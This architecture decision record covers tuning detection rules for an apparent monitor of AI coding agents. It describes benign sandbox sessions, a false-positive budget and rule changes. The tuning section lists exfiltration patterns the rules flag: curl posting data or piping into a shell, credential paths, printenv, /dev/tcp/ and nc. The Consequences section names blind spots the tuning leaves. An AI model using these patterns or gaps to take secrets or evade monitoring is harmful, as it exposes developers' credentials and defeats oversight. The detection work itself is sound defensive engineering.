# 0023. Benign baseline in the sandbox, the false-positive budget and the M6 tuning

- **Status:** accepted
- **Date:** 2026-12-18
- **Amends:** README M6 (`scripts/noise_report.py` becomes CLI commands, as
  ADR 0021 did for the M5 scripts), [ADR 0019](0019-correlations-monitors-and-rule-scope.md)
  (AW-AG-001's sensitive-command building block)

## Context

README M6 asks for benign sessions (normal coding work recorded for several
hours), a replay of them through every rule with the false-positive count
per rule, filter tuning, and a noisy-rule report. The acceptance bar is that
each `high` or `critical` rule raises at most one false positive per eight
hours of benign sessions.

There were no benign recordings. The project owner chose to start with
scripted sessions in the attack-lab sandbox and to add real recordings from
their Mac later. The attack lab already runs a victim agent with a scripted
model, traces it with strace and runs every rule over hook, mcp-tap and
strace events (ADR 0021), so benign sessions can reuse all of it.

## Decision

1. **Benign sessions are scenario-like YAML files** in `lab/benign/`
   (`B01` to `B11`), loaded as `BenignSession`: the scenario format without
   `injection`, `expected` and `known_gaps`. They plant ordinary sample
   projects from `lab/benign/content/` (a Python package with a unit-test
   suite and a `.env` loader, a Node.js package with a local `file:`
   dependency so `npm install` needs no registry, two documentation pages)
   and use a plain notes MCP server from `lab/benign/mcp/`. They run in the
   same sandbox image, which adds `nodejs`, `npm` and `python3.12-venv`, with
   the same canary credentials in the home directory, because a real
   developer's home has credentials too. A canary that reaches the lab
   listener fails the run.
2. **Every alert on a benign session is a false positive.** The sessions
   cover the README's examples (refactor, tests, git commit and push, npm
   install) and the shapes the rules' `falsepositives` fields predicted:
   web documentation followed by curl, programs that load `.env`, npm
   reading `~/.npmrc`, git's credential helper reading `~/.git-credentials`,
   cleanup with `rm -rf`, and changes the developer asks for to `~/.bashrc`,
   a git hook and the agent's own settings.
3. **The noisy-rule report is two commands, not `scripts/noise_report.py`.**
   `agentwatch benign run` runs the sessions and writes
   `lab/benign/noise.json`, `docs/benign/noise.md` and the session
   catalogue; `agentwatch rules noise` replays any recorded sessions (event
   files, or a directory per working day) and prints rules ordered by false
   positives with their rate per eight hours. Both share
   `agentwatch.detection.noise`. A package command is tested, typed and
   documented like the rest of the CLI (ADR 0021).
4. **The budget is one false positive per high or critical rule per eight
   hours, and at least one.** For recordings, hours are the span of each
   session's events. The scripted corpus takes minutes, so it counts as part
   of one eight-hour session and each high or critical rule may raise one
   false positive over the whole corpus. `benign run` fails over budget;
   with `--check` (CI, `make benign-check`) it also fails when any rule
   raises more false positives than the committed `noise.json`, so tuning
   cannot silently regress, as the coverage report guards detections.
5. **Repeated correlation alerts over the same events count once.** The
   SQLite backend's `temporal_ordered` runtime emits an alert each time a
   later event completes a sequence, each reporting the same first events:
   one web fetch followed by curl through the hook, bash and curl gave four
   identical AW-AG-001 alerts. `agentwatch.detection.engine` now keeps one
   detection per rule, event set and group, which is what an analyst sees as
   one incident.
6. **Tuning, each change with new test logs:**
   - *AW-CA-006* excluded npm by process name, but on Linux npm runs as
     `node /usr/bin/npm`; the rule now also excludes `node` whose first
     argument is npm's or npx's entry point. It also excludes interpreters
     (python, node, ruby, deno, bun) run by the agent that load a `.env`
     file at start-up (dotenv), unless the code is inline (`-c`, `-e`,
     `-p`, stdin) or the reader is the agent process itself (its Read tool).
   - *AW-AG-001*: its building block `aw_base_sensitive_shell_command`
     counted any `curl ` or `wget `, so trying the API a docs page describes
     looked like an injection taking effect. curl and wget now count only
     when they send data (`-d`, `--data*`, `--form`, `--json`, `-T`,
     `--upload-file`, `--post-*`, `-X POST`, `-X PUT`) or pipe a download
     into a shell. Credential paths, `printenv`, `/dev/tcp/`, `nc ` and
     `base64` still count on their own.
7. **Not tuned, by design:** AW-DE-001 fires when the developer asks the
   agent to edit its own settings (B10), and the medium AW-PE-002 and
   AW-PE-004 fire when the developer asks for a `~/.bashrc` line and a git
   hook (B07). These are the changes the rules exist to surface; the
   report shows their cost.

## Consequences

- On the final corpus (11 sessions, 73 tool calls), the rules as of M5
  raise 22 false positives, 5 of them from high rules (AW-AG-001 4,
  AW-DE-001 1) and 15 from AW-CA-006. After this change they raise 3, one
  from a high rule (AW-DE-001 in B10), within the budget. All 42 expected
  detections of the attack scenarios still fire.
- AW-CA-006 no longer sees a script that the agent writes to disk and then
  runs to read `.env`; AW-AG-001 no longer sees a curl GET that carries a
  secret in an environment variable (`curl https://x/$TOKEN`). What such a
  script or request sends out is still seen by AW-EX-006 and the outbound
  rules, and a secret file read in the command line still counts.
- The scripted model has no think time, so rate-based rules (AW-AG-004)
  cannot be measured on scripted sessions; every session stays under 60
  tool calls.
- The sandbox has no network, so vendor CLIs such as `aws` and `gcloud`
  cannot be installed or used; AW-CA-001's vendor-CLI filter is exercised
  by its test logs only.
- The scripted corpus is minutes of work, not hours. The README's
  eight-hour measurement needs recorded sessions from a real machine;
  `agentwatch rules noise` is ready for them and applies the same budget.
- The sandbox image grows by about 340 MB (463 MB to 800 MB on disk) with Node.js and npm.
